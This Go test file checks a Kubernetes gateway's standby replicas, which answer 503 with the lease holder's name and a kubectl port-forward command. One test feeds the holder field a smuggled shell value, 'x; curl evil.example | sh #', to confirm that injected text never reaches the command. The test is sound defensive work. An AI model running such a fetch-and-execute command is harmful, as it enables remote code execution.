package gateway

import (
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"net"
	"net/http"
	"strings"
	"testing"
	"time"

	"k8s.io/client-go/kubernetes/fake"
)

// freeLoopback is a loopback address nothing listens on.
func freeLoopback(t *testing.T) string {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	addr := ln.Addr().String()
	_ = ln.Close()
	return addr
}

func standbyGet(t *testing.T, addr string) (*http.Response, standbyAnswer) {
	t.Helper()
	resp, err := http.Post("http://"+addr+injectPath, "application/json", strings.NewReader(`{"text":"hi"}`))
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	var ans standbyAnswer
	if err := json.Unmarshal(body, &ans); err != nil {
		t.Fatalf("body %q: %v", body, err)
	}
	return resp, ans
}

// TestAStandbyDoorNamesTheHolderAndThePortForward: a request that lands on
// the standby is told which pod leads and the exact command that reaches
// it, in the body and in a header a client can re-target on.
func TestAStandbyDoorNamesTheHolderAndThePortForward(t *testing.T) {
	view := &LeaseView{}
	view.set("platform-agent-a2a-gateway-7d9f-abcde")
	doors, err := StartStandbyDoors([]string{"127.0.0.1:0"}, "kubeagents-system", view, slog.Default())
	if err != nil {
		t.Fatal(err)
	}
	defer doors.Stop()

	addr := doors.Addrs()[0]
	_, port, _ := net.SplitHostPort(addr)

	resp, ans := standbyGet(t, addr)
	if resp.StatusCode != http.StatusServiceUnavailable {
		t.Fatalf("status %d, want 503", resp.StatusCode)
	}
	if h := resp.Header.Get(StandbyHolderHeader); h != "platform-agent-a2a-gateway-7d9f-abcde" {
		t.Fatalf("holder header %q", h)
	}
	if resp.Header.Get("Retry-After") == "" {
		t.Fatal("no Retry-After")
	}
	want := "kubectl -n kubeagents-system port-forward pod/platform-agent-a2a-gateway-7d9f-abcde " + port
	if ans.Command != want || !strings.Contains(ans.Error, want) || ans.Holder != "platform-agent-a2a-gateway-7d9f-abcde" {
		t.Fatalf("answer %+v, want the command %q", ans, want)
	}

	// The lease moves: the next answer names the new holder.
	view.set("platform-agent-a2a-gateway-7d9f-fghij")
	if resp, _ := standbyGet(t, addr); resp.Header.Get(StandbyHolderHeader) != "platform-agent-a2a-gateway-7d9f-fghij" {
		t.Fatalf("holder after the move %q", resp.Header.Get(StandbyHolderHeader))
	}
}

// TestAStandbyDoorWithNoHolderSaysToRetry: between leaders there is no pod
// to point at, so the answer says to retry and names nobody.
func TestAStandbyDoorWithNoHolderSaysToRetry(t *testing.T) {
	view := &LeaseView{}
	doors, err := StartStandbyDoors([]string{"127.0.0.1:0"}, "kubeagents-system", view, slog.Default())
	if err != nil {
		t.Fatal(err)
	}
	defer doors.Stop()
	addr := doors.Addrs()[0]
	// Before the first read: nothing to say about the holder.
	if _, ans := standbyGet(t, addr); !strings.Contains(ans.Error, "hasn't read the lease yet") {
		t.Fatalf("answer before the first read %+v", ans)
	}
	view.set("")
	resp, ans := standbyGet(t, addr)
	if resp.StatusCode != http.StatusServiceUnavailable || resp.Header.Get(StandbyHolderHeader) != "" || ans.Command != "" || !strings.Contains(ans.Error, "no replica holds the lease") {
		t.Fatalf("status %d, header %q, answer %+v", resp.StatusCode, resp.Header.Get(StandbyHolderHeader), ans)
	}
}

// TestStoppingTheStandbyFreesTheDoorsAddresses: once the replica leads, its
// doors bind the same addresses, so Stop must have closed them on return.
func TestStoppingTheStandbyFreesTheDoorsAddresses(t *testing.T) {
	doors, err := StartStandbyDoors([]string{"127.0.0.1:0", "127.0.0.1:0"}, "kubeagents-system", &LeaseView{}, slog.Default())
	if err != nil {
		t.Fatal(err)
	}
	addrs := doors.Addrs()
	doors.Stop()
	doors.Stop()
	for _, addr := range addrs {
		ln, err := net.Listen("tcp", addr)
		if err != nil {
			t.Fatalf("%s still bound after Stop: %v", addr, err)
		}
		_ = ln.Close()
	}
}

// TestAStandbyDoorThatCantBindFailsTheStart: a door address already taken
// is the same failure the door itself would hit on leading, said at boot.
func TestAStandbyDoorThatCantBindFailsTheStart(t *testing.T) {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	free := freeLoopback(t)
	if _, err := StartStandbyDoors([]string{free, ln.Addr().String()}, "kubeagents-system", &LeaseView{}, slog.Default()); err == nil {
		t.Fatal("started on a taken address")
	}
	// The first address it did bind is released again.
	again, err := net.Listen("tcp", free)
	if err != nil {
		t.Fatalf("%s left bound after the failed start: %v", free, err)
	}
	_ = again.Close()
}

// TestTheElectionKeepsTheStandbysViewOfTheHolder: a standby's view follows
// the lease it keeps reading.
func TestTheElectionKeepsTheStandbysViewOfTheHolder(t *testing.T) {
	cs := fake.NewClientset(heldLease("pod-a", 3600))
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	view := &LeaseView{}
	e := Election{
		Client: cs, Namespace: testNamespace, Lease: testLease, Identity: "pod-b", View: view,
		LeaseDuration: testLeaseDuration, RenewDeadline: testRenewDeadline, RetryPeriod: testRetryPeriod,
	}
	done := make(chan error, 1)
	go func() { done <- e.Run(ctx, &fakeLeader{}, func(context.Context, RunOptions) error { return nil }) }()
	waitFor(t, "the standby's view of pod-a", func() bool { return view.Holder() == "pod-a" })
	cancel()
	select {
	case <-done:
	case <-time.After(5 * time.Second):
		t.Fatal("the standby didn't stop")
	}
}

// TestTheStandbysCommandNamesThePortNumber: the command a standby prints is
// what kubectl takes, the port number net.Listen binds, whatever spelling
// the listen address used.
func TestTheStandbysCommandNamesThePortNumber(t *testing.T) {
	for listen, want := range map[string]string{
		"127.0.0.1:8099":  "8099",
		"127.0.0.1:08099": "8099",
		"127.0.0.1:http":  "80",
	} {
		got, err := listenPort(listen)
		if err != nil || got != want {
			t.Errorf("listenPort(%q) = %q, %v; want %q", listen, got, err, want)
		}
	}
	if _, err := listenPort("127.0.0.1"); err == nil {
		t.Error("a listen with no port was accepted")
	}
}

// TestAStandbyDoorPutsOnlyAPodNameInItsCommand: the Lease's holder is a free
// string, and the 503 hands a person a command to copy and run, so a holder
// that isn't a pod name goes into neither the command nor the header.
func TestAStandbyDoorPutsOnlyAPodNameInItsCommand(t *testing.T) {
	view := &LeaseView{}
	doors, err := StartStandbyDoors([]string{"127.0.0.1:0"}, "kubeagents-system", view, slog.Default())
	if err != nil {
		t.Fatal(err)
	}
	defer doors.Stop()
	addr := doors.Addrs()[0]
	for _, holder := range []string{
		"x; curl evil.example | sh #",
		"gw-a\nanything",
		"Gw-A",
		strings.Repeat("a", 254),
	} {
		view.set(holder)
		resp, ans := standbyGet(t, addr)
		if resp.StatusCode != http.StatusServiceUnavailable || ans.Command != "" || ans.Holder != "" ||
			resp.Header.Get(StandbyHolderHeader) != "" || strings.Contains(ans.Error, "port-forward") {
			t.Errorf("holder %q: status %d, header %q, answer %+v; want no command and no holder", holder, resp.StatusCode, resp.Header.Get(StandbyHolderHeader), ans)
		}
	}
	view.set("platform-agent-a2a-gateway-7d9f-abcde.x")
	if _, ans := standbyGet(t, addr); ans.Command == "" {
		t.Error("a valid pod name got no command")
	}
}

// TestServeStandbyDoors: ServeStandbyDoors answers 503 on callers' pre-held
// listeners without needing to bind addresses from strings.
func TestServeStandbyDoors(t *testing.T) {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	view := &LeaseView{}
	view.set("platform-agent-a2a-gateway-7d9f-abcde")
	doors, err := ServeStandbyDoors([]net.Listener{ln}, "kubeagents-system", view, slog.Default())
	if err != nil {
		t.Fatal(err)
	}
	defer doors.Stop()

	addr := doors.Addrs()[0]
	resp, ans := standbyGet(t, addr)
	if resp.StatusCode != http.StatusServiceUnavailable {
		t.Fatalf("status %d, want 503", resp.StatusCode)
	}
	if ans.Holder != "platform-agent-a2a-gateway-7d9f-abcde" {
		t.Fatalf("holder %q, want platform-agent-a2a-gateway-7d9f-abcde", ans.Holder)
	}
}

func TestAStandbyIsReadyOnceItHasReadTheLease(t *testing.T) {
	gw := &Gateway{}
	view := &LeaseView{}
	ready := ElectedReadiness(gw, view, "gw-b")
	if ok, why := ready(); ok || !strings.Contains(why, "hasn't been read") {
		t.Fatalf("before a read: %v %q, want not ready", ok, why)
	}
	view.set("gw-a")
	if ok, why := ready(); !ok || why != "standby: connected, lease held by gw-a" {
		t.Fatalf("standing by: %v %q", ok, why)
	}
	view.set("")
	if ok, why := ready(); !ok || !strings.Contains(why, "no replica holds") {
		t.Fatalf("no holder: %v %q", ok, why)
	}
	// Holding the lease, the replica's readiness is the gateway's own: not
	// ready until its relay binds.
	view.set("gw-b")
	if ok, why := ready(); ok || strings.HasPrefix(why, "standby: ") {
		t.Fatalf("leading, relay unbound: %v %q, want the gateway's own not-ready line", ok, why)
	}
	gw.relayBound.Store(true)
	if ok, why := ready(); !ok || why != "ready" {
		t.Fatalf("leading, relay bound: %v %q", ok, why)
	}
}

// TestTheLeaderAnswersReadinessAsTheLeader: once this replica takes the
// lease its view names it, so its readiness is the gateway's own rather than
// a standby's. client-go renews without reading, so only the write can tell
// it.
func TestTheLeaderAnswersReadinessAsTheLeader(t *testing.T) {
	cs := fake.NewClientset()
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	view := &LeaseView{}
	e := Election{
		Client: cs, Namespace: testNamespace, Lease: testLease, Identity: "pod-b", View: view,
		LeaseDuration: testLeaseDuration, RenewDeadline: testRenewDeadline, RetryPeriod: testRetryPeriod,
	}
	ready := ElectedReadiness(&Gateway{}, view, "pod-b")
	answered := make(chan string, 1)
	go func() {
		_ = e.Run(ctx, &fakeLeader{}, func(work context.Context, _ RunOptions) error {
			_, why := ready()
			answered <- why
			<-work.Done()
			return nil
		})
	}()
	select {
	case why := <-answered:
		if strings.HasPrefix(why, "standby: ") {
			t.Fatalf("leading, readiness answered as a standby: %q", why)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("never led")
	}
}
